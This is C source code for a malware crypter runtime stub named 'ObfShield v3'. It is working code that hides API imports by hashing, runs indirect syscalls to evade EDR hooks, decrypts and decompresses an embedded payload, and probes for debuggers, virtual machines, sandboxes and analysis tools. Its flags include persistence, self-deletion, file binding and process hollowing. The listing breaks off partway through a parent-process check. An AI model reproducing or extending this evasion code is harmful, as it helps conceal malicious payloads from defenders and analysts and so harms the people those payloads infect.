/* ObfShield v3 runtime stub - compiled per-build by obfshield.py
 * No CRT, no static imports: all Win32/NT APIs resolved by ROR13 hash via PEB LDR.
 */
#define _WIN32_WINNT 0x0601
#include <stdint.h>
#include <stddef.h>
#define MAX_PATH 260
#if OS64
#define WINAPI
#define NTAPI
#else
#define WINAPI __attribute__((stdcall))
#define NTAPI __attribute__((stdcall))
#endif

#if defined(__x86_64__) || defined(_M_X64)
#define OS64 1
typedef uint64_t uptr;
#else
#define OS64 0
typedef uint32_t uptr;
#endif

/* ---- feature flags (patched per build) ---- */
#define CFG_ANTI_DEBUG     __CFG_ANTI_DEBUG__
#define CFG_ANTI_VM        __CFG_ANTI_VM__
#define CFG_ANTI_ANALYSIS  __CFG_ANTI_ANALYSIS__
#define CFG_ANTI_DUMP      __CFG_ANTI_DUMP__
#define CFG_DELAY          __CFG_DELAY__
#define CFG_INDIRECT_SYSCALL __CFG_INDIRECT_SYSCALL__
#define CFG_API_HASHING    __CFG_API_HASHING__
#define CFG_BLOCK_DLL      __CFG_BLOCK_DLL__
#define CFG_VEH_VAULT      __CFG_VEH_VAULT__
#define CFG_PERSISTENCE    __CFG_PERSISTENCE__
#define CFG_MELT           __CFG_MELT__
#define CFG_MUTEX          __CFG_MUTEX__
#define CFG_BINDER         __CFG_BINDER__
#define CFG_ENCRYPTION     __CFG_ENCRYPTION__
#define CFG_COMPRESSION    __CFG_COMPRESSION__
#define CFG_OEP_RVA        __CFG_OEP_RVA__
#define CFG_IMAGE_SIZE     __CFG_IMAGE_SIZE__
#define CFG_IMAGE_BASE     __CFG_IMAGE_BASE__
#define CFG_HOST_MODE      __CFG_HOST_MODE__      /* 0=inprocess, 1=hollowing, 2=dll, 3=shellcode */
#define CFG_SYS_COUNT      __CFG_SYS_COUNT__

/* ---- embedded config ---- */
#define CFGSEC
static const unsigned char g_payload[] CFGSEC = { __PAYLOAD_BYTES__ };
static const unsigned int  g_payload_len CFGSEC = __PAYLOAD_LEN__;
static const unsigned int  g_payload_raw_len = __PAYLOAD_RAW_LEN__;
static const unsigned char g_key[32] CFGSEC = { __KEY_BYTES__ };
static const unsigned char g_nonce[12] CFGSEC = { __NONCE_BYTES__ };

/* obfuscated strings: __STR_*__ expanded by builder into {enc}, len, key */
typedef struct { const unsigned char* enc; uint32_t len; unsigned char key; } OSTr;
#define OSTr(name) (OSTr){ g_s_##name##_enc, sizeof(g_s_##name##_enc), g_s_##name##_key }
static const unsigned char g_s_host_enc[] CFGSEC = { __STR_HOST__ };
static const unsigned char g_s_host_key CFGSEC = __KEY_HOST__;
static const unsigned char g_s_drop_enc[] CFGSEC = { __STR_DROP__ };
static const unsigned char g_s_drop_key CFGSEC = __KEY_DROP__;
static const unsigned char g_s_runval_enc[] CFGSEC = { __STR_RUNVAL__ };
static const unsigned char g_s_runval_key CFGSEC = __KEY_RUNVAL__;
static const unsigned char g_s_task_enc[] CFGSEC = { __STR_TASK__ };
static const unsigned char g_s_task_key CFGSEC = __KEY_TASK__;
static const unsigned char g_s_mutex_enc[] CFGSEC = { __STR_MUTEX__ };
static const unsigned char g_s_mutex_key CFGSEC = __KEY_MUTEX__;
static const unsigned char g_s_bind_enc[] CFGSEC = { __STR_BIND__ };
static const unsigned char g_s_bind_key CFGSEC = __KEY_BIND__;
static const unsigned char g_s_bindname_enc[] CFGSEC = { __STR_BINDNAME__ };
static const unsigned char g_s_bindname_key CFGSEC = __KEY_BINDNAME__;
static const unsigned char g_s_wmi_enc[] CFGSEC = { __STR_WMI__ };
static const unsigned char g_s_wmi_key CFGSEC = __KEY_WMI__;
static const unsigned char g_persist_mask CFGSEC = __PERSIST_MASK__;
static const unsigned char g_custom_mask CFGSEC  = __CUSTOM_MASK__;  /* bit0: custom drop path */

#if CFG_BINDER
typedef struct { const char* name; uint32_t name_len; uint32_t size; uint32_t exec; const unsigned char* data; } BoundFile;
__BIND_TABLE__
#endif

/* ---- ROR13 API hash table (filled by ResolveAPIs) ---- */
enum {
    __API_ENUM__,
    API_COUNT
};
static void* g_api[API_COUNT] CFGSEC;
static const uint32_t g_api_hash[API_COUNT] CFGSEC = { __API_HASHES__ };
static const uint32_t g_api_mod[API_COUNT] CFGSEC  = { __API_MODS__ };

/* ---- polymorphic junk ---- */
__POLY_JUNK__

/* ---- minimal primitives (no CRT) ---- */
/* compiler-emitted libc symbol replacements (keeps PE import table empty) */
void* memcpy(void* d, const void* s, size_t n){
    unsigned char* a=(unsigned char*)d; const unsigned char* b=(const unsigned char*)s;
    for(size_t i=0;i<n;i++) a[i]=b[i]; return d;
}
void* memset(void* d, int c, size_t n){
    unsigned char* a=(unsigned char*)d; for(size_t i=0;i<n;i++) a[i]=(unsigned char)c; return d;
}
size_t strlen(const char* s){ size_t n=0; while(s[n]) n++; return n; }
void ___chkstk_ms(void){}
void __chkstk(void){}

static void xmemcpy(void* dst, const void* src, size_t n){
    unsigned char* d=(unsigned char*)dst; const unsigned char* s=(const unsigned char*)src;
    for(size_t i=0;i<n;i++) d[i]=s[i];
}
static void xmemset(void* d, int v, size_t n){
    unsigned char* p=(unsigned char*)d; for(size_t i=0;i<n;i++) p[i]=(unsigned char)v;
}
static size_t xstrlen(const char* s){ size_t n=0; while(s[n]) n++; return n; }
static int xstrcmpi(const char* a, const char* b){
    while(*a && *b){
        char ca=*a, cb=*b;
        if(ca>='A'&&ca<='Z') ca+=32;
        if(cb>='A'&&cb<='Z') cb+=32;
        if(ca!=cb) return (unsigned char)ca-(unsigned char)cb;
        a++; b++;
    }
    return (unsigned char)*a-(unsigned char)*b;
}
static int xstrncmp(const char* a, const char* b, size_t n){
    for(size_t i=0;i<n;i++){
        if(a[i]!=b[i]) return (unsigned char)a[i]-(unsigned char)b[i];
        if(!a[i]) return 0;
    }
    return 0;
}
static void deobf(OSTr s, char* out){
    for(uint32_t i=0;i<s.len;i++) out[i]=(char)(s.enc[i] ^ ((unsigned char)((s.key + i*7) & 0xFF)));
    out[s.len]=0;
}
static uint32_t rotl32(uint32_t v, int c){ return (v<<c)|(v>>(32-c)); }
static uint32_t ror13_u8(uint32_t h, unsigned char c){
    if(c>='a'&&c<='z') c=(unsigned char)(c-32);
    return rotl32(h,13) ^ c;
}
static uint32_t hash_ascii(const char* s){
    uint32_t h=0xFFFFFFFF;
    for(; *s; s++) h=ror13_u8(h,(unsigned char)*s);
    return h;
}
static uint32_t hash_utf16_upper(const uint16_t* s, uint16_t maxlen){
    uint32_t h=0xFFFFFFFF;
    for(uint16_t i=0;i<maxlen && s[i];i++){
        unsigned char c=(unsigned char)(s[i]&0xFF);
        h=ror13_u8(h,c);
    }
    return h;
}

/* ---- PEB / LDR ---- */
typedef struct _LIST_ENTRY { struct _LIST_ENTRY *Flink, *Blink; } LIST_ENTRY;
typedef struct {
    uint16_t Length, MaximumLength;
    uint16_t* Buffer;
} UNICODE_STR;
typedef struct {
    LIST_ENTRY InLoadOrderModuleList;
    LIST_ENTRY InMemoryOrderModuleList;
    LIST_ENTRY InInitializationOrderModuleList;
    void* DllBase;
    void* EntryPoint;
    uint32_t SizeOfImage;
    UNICODE_STR FullDllName;
    UNICODE_STR BaseDllName;
    uint32_t Flags;
    uint16_t LoadCount;
    uint16_t TlsTableIndex;
} LDR_DATA_TABLE_ENTRY;
typedef struct {
    uint32_t Length;
    uint8_t Initialized;
    void* SsHandle;
    LIST_ENTRY InLoadOrderModuleList;
} PEB_LDR_DATA;
typedef struct {
    uint8_t InheritedAddressSpace, ReadImageFileExecOptions, BeingDebugged, Spare;
    void* Mutant;
    void* ImageBaseAddress;
    PEB_LDR_DATA* Ldr;
    /* rest omitted */
} PEB_T;

#if OS64
static inline PEB_T* get_peb(void){
    PEB_T* p; __asm__ __volatile__("movq %%gs:0x60, %0" : "=r"(p)); return p;
}
#else
static inline PEB_T* get_peb(void){
    PEB_T* p; __asm__ __volatile__("movl %%fs:0x30, %0" : "=r"(p)); return p;
}
#endif

static LDR_DATA_TABLE_ENTRY* find_module(uint32_t mod_hash){
    PEB_T* peb=get_peb();
    if(!peb || !peb->Ldr) return NULL;
    LIST_ENTRY* head=&peb->Ldr->InLoadOrderModuleList;
    for(LIST_ENTRY* e=head->Flink; e!=head; e=e->Flink){
        LDR_DATA_TABLE_ENTRY* m=(LDR_DATA_TABLE_ENTRY*)((unsigned char*)e - offsetof(LDR_DATA_TABLE_ENTRY, InLoadOrderModuleList));
        if(m->BaseDllName.Buffer && hash_utf16_upper(m->BaseDllName.Buffer, m->BaseDllName.Length/2)==mod_hash)
            return m;
    }
    return NULL;
}

static void* get_export(void* base, uint32_t fn_hash){
    if(!base) return NULL;
    unsigned char* b=(unsigned char*)base;
    uint32_t peoff=*(uint32_t*)(b+0x3C);
    if(*(uint16_t*)(b+peoff)!=0x4550) return NULL;
    uint16_t magic=*(uint16_t*)(b+peoff+24);
    uint32_t dd = (magic==0x20B) ? (peoff+24+112) : (peoff+24+96);
    uint32_t exp_rva=*(uint32_t*)(b+dd);
    if(!exp_rva) return NULL;
    unsigned char* exp=b+exp_rva;
    uint32_t nfuncs=*(uint32_t*)(exp+20), nnames=*(uint32_t*)(exp+24);
    uint32_t addr_funcs=*(uint32_t*)(exp+28), addr_names=*(uint32_t*)(exp+32), addr_ords=*(uint32_t*)(exp+36);
    uint32_t* names=(uint32_t*)(b+addr_names);
    uint16_t* ords=(uint16_t*)(b+addr_ords);
    uint32_t* funcs=(uint32_t*)(b+addr_funcs);
    for(uint32_t i=0;i<nnames;i++){
        const char* nm=(const char*)(b+names[i]);
        if(hash_ascii(nm)==fn_hash){
            uint16_t ord=ords[i];
            return b+funcs[ord];
        }
    }
    return NULL;
}

static void resolve_apis(void){
    for(int i=0;i<API_COUNT;i++){
        LDR_DATA_TABLE_ENTRY* m=find_module(g_api_mod[i]);
        g_api[i]=m ? get_export(m->DllBase, g_api_hash[i]) : NULL;
    }
}

/* generic Win32 typedefs */
typedef void* HANDLE;
typedef uint32_t DWORD;
typedef int BOOL;
typedef void* FARPROC;
typedef DWORD (WINAPI *pGetLastError)(void);
typedef DWORD (WINAPI *pGetCurrentProcessId)(void);
typedef HANDLE (WINAPI *pLoadLibraryA)(const char*);
typedef FARPROC (WINAPI *pGetProcAddress)(HANDLE, const char*);
typedef void (WINAPI *pExitProcess)(uint32_t);
typedef HANDLE (WINAPI *pCreateMutexA)(void*, BOOL, const char*);
typedef BOOL (WINAPI *pCreateProcessA)(const char*, char*, void*, void*, BOOL, DWORD, void*, const char*, void*, void*);
typedef HANDLE (WINAPI *pCreateFileA)(const char*, DWORD, DWORD, void*, DWORD, DWORD, HANDLE);
typedef BOOL (WINAPI *pWriteFile)(HANDLE, const void*, DWORD, DWORD*, void*);
typedef BOOL (WINAPI *pCloseHandle)(HANDLE);
typedef BOOL (WINAPI *pCopyFileA)(const char*, const char*, BOOL);
typedef BOOL (WINAPI *pDeleteFileA)(const char*);
typedef BOOL (WINAPI *pSetFileAttributesA)(const char*, DWORD);
typedef DWORD (WINAPI *pGetModuleFileNameA)(HANDLE, char*, DWORD);
typedef DWORD (WINAPI *pGetEnvironmentVariableA)(const char*, char*, DWORD);
typedef BOOL (WINAPI *pCreateDirectoryA)(const char*, void*);
typedef void (WINAPI *pSleep)(DWORD);
typedef DWORD (WINAPI *pGetTickCount)(void);
typedef BOOL (WINAPI *pQueryPerformanceFrequency)(int64_t*);
typedef BOOL (WINAPI *pQueryPerformanceCounter)(int64_t*);
typedef BOOL (WINAPI *pIsDebuggerPresent)(void);
typedef BOOL (WINAPI *pCheckRemoteDebuggerPresent)(HANDLE, BOOL*);
typedef HANDLE (WINAPI *pCreateToolhelp32Snapshot)(DWORD, DWORD);
typedef BOOL (WINAPI *pProcess32First)(HANDLE, void*);
typedef BOOL (WINAPI *pProcess32Next)(HANDLE, void*);
typedef BOOL (WINAPI *pModule32First)(HANDLE, void*);
typedef BOOL (WINAPI *pModule32Next)(HANDLE, void*);
typedef DWORD (WINAPI *pRegOpenKeyExA)(HANDLE, const char*, DWORD, DWORD, HANDLE*);
typedef DWORD (WINAPI *pRegSetValueExA)(HANDLE, const char*, DWORD, DWORD, const unsigned char*, DWORD);
typedef DWORD (WINAPI *pRegQueryValueExA)(HANDLE, const char*, DWORD, DWORD*, unsigned char*, DWORD*);
typedef DWORD (WINAPI *pRegCloseKey)(HANDLE);
typedef int (WINAPI *pGetSystemMetrics)(int);
typedef BOOL (WINAPI *pGlobalMemoryStatusEx)(void*);
typedef void (WINAPI *pGetSystemInfo)(void*);
typedef BOOL (WINAPI *pGetDiskFreeSpaceExA)(const char*, int64_t*, int64_t*, void*);
typedef DWORD (WINAPI *pGetComputerNameA)(char*, DWORD*);
typedef BOOL (WINAPI *pGetCursorPos)(void*);
typedef void* (WINAPI *pVirtualAlloc)(void*, size_t, DWORD, DWORD);
typedef BOOL (WINAPI *pVirtualFree)(void*, size_t, DWORD);
typedef BOOL (WINAPI *pVirtualProtect)(void*, size_t, DWORD, DWORD*);
typedef void (WINAPI *pFlushInstructionCache)(HANDLE, void*, size_t);
typedef HANDLE (WINAPI *pAddVectoredExceptionHandler)(DWORD, void*);
typedef BOOL (WINAPI *pSetProcessMitigationPolicy)(int, void*, size_t);
typedef BOOL (WINAPI *pGetAdaptersInfo)(void*, uint32_t*);

#define A(name) ((p##name)g_api[API_##name])

/* ---- indirect syscalls (x64) + SSN discovery ---- */
typedef struct { uint32_t ssn; void* gadget; } SysEntry;
static SysEntry g_sys[CFG_SYS_COUNT] CFGSEC;

/* SSN derivation by sorted Zw* export RVA order; gadget is 0F 05 C3 inside ntdll */
static const uint32_t g_sys_hash[CFG_SYS_COUNT] CFGSEC = { __SYS_HASHES__ };

static uint32_t find_export_rva(void* base, uint32_t fn_hash){
    if(!base) return 0;
    unsigned char* b=(unsigned char*)base;
    uint32_t peoff=*(uint32_t*)(b+0x3C);
    uint16_t magic=*(uint16_t*)(b+peoff+24);
    uint32_t dd=(magic==0x20B)?(peoff+24+112):(peoff+24+96);
    uint32_t exp_rva=*(uint32_t*)(b+dd);
    if(!exp_rva) return 0;
    unsigned char* exp=b+exp_rva;
    uint32_t nnames=*(uint32_t*)(exp+24);
    uint32_t* names=(uint32_t*)(b+*(uint32_t*)(exp+32));
    uint16_t* ords=(uint16_t*)(b+*(uint32_t*)(exp+36));
    uint32_t* funcs=(uint32_t*)(b+*(uint32_t*)(exp+28));
    for(uint32_t i=0;i<nnames;i++){
        if(hash_ascii((const char*)(b+names[i]))==fn_hash) return funcs[ords[i]];
    }
    return 0;
}

static void* find_syscall_gadget(unsigned char* b, size_t sz){
    size_t limit = (sz > 0x200000) ? 0x200000 : sz; /* first 2MB of ntdll is enough */
    for(size_t i=0;i+3<limit;i++){
        if(b[i]==0x0F && b[i+1]==0x05 && b[i+2]==0xC3) return (void*)(b+i);
    }
    return NULL;
}

static void init_syscalls(void){
#if CFG_INDIRECT_SYSCALL && OS64
    LDR_DATA_TABLE_ENTRY* ntdll=find_module(__MOD_HASH_NTDLL__u); /* NTDLL.DLL */
    if(!ntdll) return;
    unsigned char* b=(unsigned char*)ntdll->DllBase;
    size_t imgsz=ntdll->SizeOfImage;
    void* gadget=find_syscall_gadget(b, imgsz);
    if(!gadget) return;
    /* count Zw* exports in RAM for SSN derivation (handles ntdll hooks) */
    uint32_t peoff=*(uint32_t*)(b+0x3C);
    uint32_t dd=peoff+24+112;
    uint32_t exp_rva=*(uint32_t*)(b+dd);
    if(!exp_rva) return;
    unsigned char* exp=b+exp_rva;
    uint32_t nnames=*(uint32_t*)(exp+24);
    uint32_t* names=(uint32_t*)(b+*(uint32_t*)(exp+32));
    uint16_t* ords=(uint16_t*)(b+*(uint32_t*)(exp+36));
    uint32_t* funcs=(uint32_t*)(b+*(uint32_t*)(exp+28));
    for(int k=0;k<CFG_SYS_COUNT;k++){
        uint32_t trva=find_export_rva(ntdll->DllBase, g_sys_hash[k]);
        if(!trva) continue;
        uint32_t ssn=0;
        for(uint32_t i=0;i<nnames;i++){
            const char* nm=(const char*)(b+names[i]);
            if(nm[0]=='Z' && nm[1]=='w' && funcs[ords[i]] < trva) ssn++;
        }
        g_sys[k].ssn=ssn;
        g_sys[k].gadget=gadget;
    }
#endif
}

#if OS64
/* x64 Windows syscall ABI: r10=a1, rdx=a2, r8=a3, r9=a4, [rsp+40]=a5, [rsp+48]=a6
 * Stack layout before `jmp gadget`:
 *   [rsp+0..32]=5 shadow qwords, [rsp+40]=a5, [rsp+48]=a6, [rsp+56]=caller return addr.
 * `syscall; ret` returns directly to our caller with rsp balanced.
 */
static int NtCall(int idx, uptr a1, uptr a2, uptr a3, uptr a4, uptr a5, uptr a6){
#if CFG_INDIRECT_SYSCALL
    if(!g_sys[idx].gadget) return -1;
    register uptr x1 __asm__("r10")  = a1;
    register uptr x2 __asm__("rdx")  = a2;
    register uptr x3 __asm__("r8")   = a3;
    register uptr x4 __asm__("r9")   = a4;
    register uint32_t ss __asm__("r11d") = g_sys[idx].ssn;
    register void* gt __asm__("rcx") = g_sys[idx].gadget;
    /* [rsp+40]=a5, [rsp+48]=a6, [rsp+56]=caller return addr; only volatile regs touched */
    __asm__ volatile(
        "sub $56, %%rsp\n\t"
        "mov %[a5], 40(%%rsp)\n\t"
        "mov %[a6], 48(%%rsp)\n\t"
        "mov %[ss], %%eax\n\t"
        "jmp *%[gt]\n\t"
        :
        : "r"(x1), "r"(x2), "r"(x3), "r"(x4), [ss]"r"(ss), [gt]"r"(gt),
          [a5]"r"(a5), [a6]"r"(a6)
        : "memory"
    );
    return -1; /* unreachable: `syscall; ret` returns to NtCall's caller */
#else
    typedef int (NTAPI *pZw)(uptr,uptr,uptr,uptr,uptr,uptr);
    LDR_DATA_TABLE_ENTRY* m=find_module(__MOD_HASH_NTDLL__u);
    if(!m) return -1;
    pZw fn=(pZw)get_export(m->DllBase, g_sys_hash[idx]);
    if(!fn) return -1;
    return fn(a1,a2,a3,a4,a5,a6);
#endif
    return -1;
}
#else
/* x86: call hashed ntdll Zw* directly (indirect syscalls are x64-only) */
static int NtCall(int idx, uptr a1, uptr a2, uptr a3, uptr a4, uptr a5, uptr a6){
    typedef int (NTAPI *pZw)(uptr,uptr,uptr,uptr,uptr,uptr);
    LDR_DATA_TABLE_ENTRY* m=find_module(__MOD_HASH_NTDLL__u);
    if(!m) return -1;
    pZw fn=(pZw)get_export(m->DllBase, g_sys_hash[idx]);
    if(!fn) return -1;
    return fn(a1,a2,a3,a4,a5,a6);
}
#endif

enum { __SYS_ENUM__, SYS_COUNT_ENUM };

/* =============================================================
 * Crypto / decompression
 * ============================================================= */
static void qround(uint32_t* s, int a,int b,int c,int d){
    s[a]+=s[b]; s[d]^=s[a]; s[d]=rotl32(s[d],16);
    s[c]+=s[d]; s[b]^=s[c]; s[b]=rotl32(s[b],12);
    s[a]+=s[b]; s[d]^=s[a]; s[d]=rotl32(s[d],8);
    s[c]+=s[d]; s[b]^=s[c]; s[b]=rotl32(s[b],7);
}
static void chacha20_block(uint32_t out[16], const uint32_t in[16]){
    uint32_t x[16]; for(int i=0;i<16;i++) x[i]=in[i];
    for(int i=0;i<10;i++){
        qround(x,0,4,8,12); qround(x,1,5,9,13); qround(x,2,6,10,14); qround(x,3,7,11,15);
        qround(x,0,5,10,15); qround(x,1,6,11,12); qround(x,2,7,8,13); qround(x,3,4,9,14);
    }
    for(int i=0;i<16;i++) out[i]=x[i]+in[i];
}
/* decrypt slice starting at byte offset `base_off` (64-byte aligned chunks) */
static void chacha20_xor_at(unsigned char* data, size_t len, size_t base_off, uint32_t counter){
    uint32_t st[16];
    st[0]=0x61707865; st[1]=0x3320646e; st[2]=0x79622d32; st[3]=0x6b206574;
    for(int i=0;i<8;i++) st[4+i]=((uint32_t)g_key[i*4]) | ((uint32_t)g_key[i*4+1]<<8) |
        ((uint32_t)g_key[i*4+2]<<16) | ((uint32_t)g_key[i*4+3]<<24);
    st[12]=counter;
    for(int i=0;i<3;i++) st[13+i]=((uint32_t)g_nonce[i*4]) | ((uint32_t)g_nonce[i*4+1]<<8) |
        ((uint32_t)g_nonce[i*4+2]<<16) | ((uint32_t)g_nonce[i*4+3]<<24);
    size_t off=0;
    while(off<len){
        uint32_t blk[16], s[16]; for(int i=0;i<16;i++) s[i]=st[i];
        chacha20_block(blk,s);
        unsigned char ks[64];
        for(int i=0;i<16;i++){
            ks[i*4]=(unsigned char)(blk[i]&0xFF);
            ks[i*4+1]=(unsigned char)((blk[i]>>8)&0xFF);
            ks[i*4+2]=(unsigned char)((blk[i]>>16)&0xFF);
            ks[i*4+3]=(unsigned char)((blk[i]>>24)&0xFF);
        }
        size_t chunk=(len-off>64)?64:(len-off);
        size_t g=base_off+off;
        size_t ki=(g%64);
        for(size_t i=0;i<chunk;i++) data[off+i]^=ks[(ki+i)&63];
        off+=chunk;
        st[12]++;
    }
}
static int lzss_decompress(const unsigned char* in, size_t in_len, unsigned char* out, size_t out_len){
    size_t ip=0, op=0;
    while(ip<in_len && op<out_len){
        unsigned char flags=in[ip++];
        for(int bit=0; bit<8 && op<out_len; bit++){
            if(ip>=in_len && !((flags>>bit)&1)) break;
            if(flags&(1<<bit)){
                if(ip>=in_len) return -1;
                out[op++]=in[ip++];
            } else {
                if(ip+1>in_len) return -1;
                unsigned char b1=in[ip++], b2=in[ip++];
                size_t off=(((size_t)b1<<4)|((size_t)b2>>4))+1;
                size_t ln=((size_t)b2&0x0F)+3;
                if(off>op) return -2;
                for(size_t k=0;k<ln && op<out_len;k++){ out[op]=out[op-off]; op++; }
            }
        }
    }
    return (op==out_len)?0:-3;
}
static void wipe(unsigned char* p, size_t n){ volatile unsigned char* v=p; for(size_t i=0;i<n;i++) v[i]=0; }

/* =============================================================
 * Anti-debug / anti-VM / anti-analysis (+ deeper checks)
 * ============================================================= */
static int ad_peb(void){ PEB_T* p=get_peb(); return p && p->BeingDebugged; }
static int ad_nt_global_flag(void){
    PEB_T* p=get_peb(); if(!p) return 0;
#if OS64
    return (*(uint32_t*)((unsigned char*)p+0xBC) & 0x70)!=0;
#else
    return (*(uint32_t*)((unsigned char*)p+0x68) & 0x70)!=0;
#endif
}
static int ad_debug_object(void){
    HANDLE h=NULL;
    /* NtQueryInformationProcess = idx SYS_NtQueryInformationProcess */
    int st=NtCall(SYS_NtQueryInformationProcess, (uptr)(uptr)-1, 30, (uptr)&h, sizeof(h), 0, 0);
    /* NT_SUCCESS on x64 returns 0; x86 NTSTATUS may be positive */
    if((st==0 || st>0) && h){ A(CloseHandle)(h); return 1; }
    return 0;
}
static int ad_qpc(void){
    int64_t f1,f2,fr;
    if(!A(QueryPerformanceFrequency)(&fr) || !fr) return 0;
    A(QueryPerformanceCounter)(&f1);
    volatile uint32_t x=0; for(uint32_t i=0;i<100000;i++) x^=i;
    A(QueryPerformanceCounter)(&f2);
    double ms=(double)(f2-f1)*1000.0/(double)fr;
    return ms>500.0;
}
static int is_debugger(void){
    if(A(IsDebuggerPresent)()) return 1;
    if(ad_peb()) return 1;
    if(ad_nt_global_flag()) return 1;
    BOOL d=0; A(CheckRemoteDebuggerPresent)((HANDLE)(uptr)-1, &d); if(d) return 1;
    if(ad_qpc()) return 1;
    if(ad_debug_object()) return 1;
    return 0;
}

static void cpuid_ex(int o[4], int leaf, int sub){
#if defined(__GNUC__)
    __asm__ __volatile__("cpuid" : "=a"(o[0]),"=b"(o[1]),"=c"(o[2]),"=d"(o[3]) : "a"(leaf),"c"(sub));
#else
    (void)leaf; (void)sub; o[0]=o[1]=o[2]=o[3]=0;
#endif
}
static int av_cpuid(void){
    int c[4]={0};
    cpuid_ex(c,1,0);
    if(c[2] & (1u<<31)) return 1;
    cpuid_ex(c,0x40000000,0);
    if((uint32_t)c[0]>=0x40000000u && c[1]) return 1;
    return 0;
}
static int av_resources(void){
    /* MemoryStatusEx: dwLength, dwMemoryLoad, ullTotalPhys, ullAvailPhys, ullTotalPageFile, ullAvailPageFile, ullTotalVirtual, ullAvailVirtual, ullAvailExtendedVirtual */
    unsigned char ms[64]; xmemset(ms,0,sizeof(ms));
    *(uint32_t*)ms=sizeof(ms);
    if(A(GlobalMemoryStatusEx)(ms)){
        uint64_t total=*(uint64_t*)(ms+8);
        if(total < (2ULL*1024*1024*1024)) return 1;
    }
    unsigned char si[64]; A(GetSystemInfo)(si);
    uint32_t cpus=*(uint32_t*)(si+(OS64?32:20));
    if(cpus<2) return 1;
    int64_t tot=0;
    if(A(GetDiskFreeSpaceExA)("C:\\", 0, &tot, 0) && tot < (60LL*1024*1024*1024)) return 1;
    if(A(GetSystemMetrics)(0) < 1024 || A(GetSystemMetrics)(1) < 768) return 1; /* SM_CXSCREEN/SM_CYSCREEN */
    return 0;
}
static int av_procs(void){
    const char* bad[]={"vmtoolsd.exe","vmwaretray.exe","vmwareuser.exe","vboxservice.exe",
        "vboxtray.exe","xenservice.exe","qemu-ga.exe","vmsrvc.exe","prl_tools.exe",
        "procexp.exe","procmon.exe","windbg.exe","x64dbg.exe","ida.exe","ida64.exe",
        "ghidra.exe","ollydbg.exe","cheatengine.exe","frida-server.exe","cuckoo.exe",NULL};
    HANDLE s=A(CreateToolhelp32Snapshot)(2,0); /* TH32CS_SNAPPROCESS */
    if(s==(HANDLE)(uptr)-1) return 0;
    unsigned char pe[300]; *(uint32_t*)pe=sizeof(pe);
    int found=0;
    if(A(Process32First)(s,pe)){
        do{
            const char* nm=(const char*)(pe + (OS64?0x2C:0x24)); /* szExeFile */
            for(int i=0;bad[i];i++) if(xstrcmpi(nm,bad[i])==0){ found=1; break; }
        }while(!found && A(Process32Next)(s,pe));
    }
    A(CloseHandle)(s);
    return found;
}
static int av_modules(void){
    const char* bad[]={"vmmouse.sys","vmhgfs.sys","vboxmouse.sys","vboxsf.sys",
        "vmci.sys","vmxnet3.sys","vboxguest.sys","qemu-ga.exe",NULL};
    DWORD pid=(DWORD)(uptr)A(GetCurrentProcessId)();
    HANDLE s=A(CreateToolhelp32Snapshot)(8 /* TH32CS_SNAPMODULE */,pid);
    if(s==(HANDLE)(uptr)-1) return 0;
    unsigned char me[300]; *(uint32_t*)me=sizeof(me);
    int found=0;
    if(A(Module32First)(s,me)){
        do{
            const char* nm=(const char*)(me+(OS64?0x30:0x20)); /* szModule */
            for(int i=0;bad[i];i++) if(xstrcmpi(nm,bad[i])==0){ found=1; break; }
        }while(!found && A(Module32Next)(s,me));
    }
    A(CloseHandle)(s);
    return found;
}
static int av_reg_bios(void){
    const char* keys[]={
        "SOFTWARE\\VMware, Inc.\\VMware Tools",
        "SOFTWARE\\Oracle\\VirtualBox Guest Additions",
        "SYSTEM\\CurrentControlSet\\Services\\VBoxGuest",
        "SYSTEM\\CurrentControlSet\\Services\\vmci",
        "HARDWARE\\DESCRIPTION\\System\\BIOS",
        "HARDWARE\\DESCRIPTION\\System",
        NULL};
    int score=0;
    for(int i=0;keys[i];i++){
        HANDLE h=NULL;
        if(A(RegOpenKeyExA)((HANDLE)(uptr)0x80000002, keys[i], 0, 0x20019, &h)==0){
            if(i<4) score+=2;
            else {
                unsigned char buf[512]; uint32_t sz=sizeof(buf), typ=0;
                if(A(RegQueryValueExA)(h, "SystemManufacturer", 0, &typ, buf, &sz)==0 && typ==1){
                    if(xstrcmpi((const char*)buf,"VMware, Inc.")==0 ||
                       xstrcmpi((const char*)buf,"innotek GmbH")==0 ||
                       xstrcmpi((const char*)buf,"QEMU")==0 ||
                       xstrcmpi((const char*)buf,"Xen")==0 ||
                       xstrcmpi((const char*)buf,"Microsoft Corporation")==0) score+=2;
                }
            }
            A(RegCloseKey)(h);
        }
    }
    return score>=2;
}
static int av_mac_oui(void){
    /* IP_ADAPTER_INFO: 640-byte buffer sufficient for first adapter */
    unsigned char buf[640]; uint32_t sz=sizeof(buf);
    xmemset(buf,0,sz);
    if(A(GetAdaptersInfo)(buf,&sz)!=0) return 0;
    const unsigned char* mac=buf+(OS64?404:400); /* Address[6] in IP_ADAPTER_INFO */
    /* common virtual MAC prefixes */
    static const unsigned char ouis[][3]={{0x00,0x0C,0x29},{0x00,0x1C,0x42},{0x00,0x50,0x56},
        {0x00,0x15,0x5D},{0x52,0x54,0x00},{0x08,0x00,0x27},{0x0A,0x00,0x27}};
    for(int i=0;i<7;i++)
        if(mac[0]==ouis[i][0]&&mac[1]==ouis[i][1]&&mac[2]==ouis[i][2]) return 1;
    return 0;
}
static int is_vm(void){
    int score=0;
    if(av_cpuid()) score+=2;
    if(av_resources()) score+=1;
    if(av_procs()) score+=2;
    if(av_modules()) score+=2;
    if(av_reg_bios()) score+=2;
    if(av_mac_oui()) score+=1;
    return score>=2;
}
static int aa_sleep_skip(void){
    uint32_t t1=A(GetTickCount)(); A(Sleep)(1500);
    return (A(GetTickCount)()-t1) < 1200;
}
static int aa_interaction(void){
    unsigned char p1[8],p2[8];
    A(GetCursorPos)(p1); A(Sleep)(700); A(GetCursorPos)(p2);
    int moved=(*(int*)p1!=*(int*)p2)||(*(int*)(p1+4)!=*(int*)(p2+4));
    int up=A(GetTickCount)()>(5*60*1000);
    return (!moved && !up);
}
static int aa_parent(void){
    DWORD pid=(DWORD)(uptr)A(GetCurrentProcessId)();
    HANDLE s=A(CreateToolhelp32Snapshot)(2,0);
    if(s==(HANDLE)(uptr)-1) return 0;
    unsigned char pe[300]; *(uint32_t*)pe=sizeof(pe);
    DWORD parent=0;
    if(A(Process32First)(s,pe)){
        do{
            DWORD p=*(uint32_t*)(pe+8); /* th32ProcessID */
            if(p==pid){ parent=*(uint32_t*)(pe+(OS64?0x20:0x18)); break; } /* th32ParentProcessID */
        }while(A(Process32Next)(s,pe));
    }
    A(CloseHandle)(s);
    if(!parent) return 0;
    /* check parent against snapshot */
    s=A(CreateToolhelp32Snapshot)(2,0);
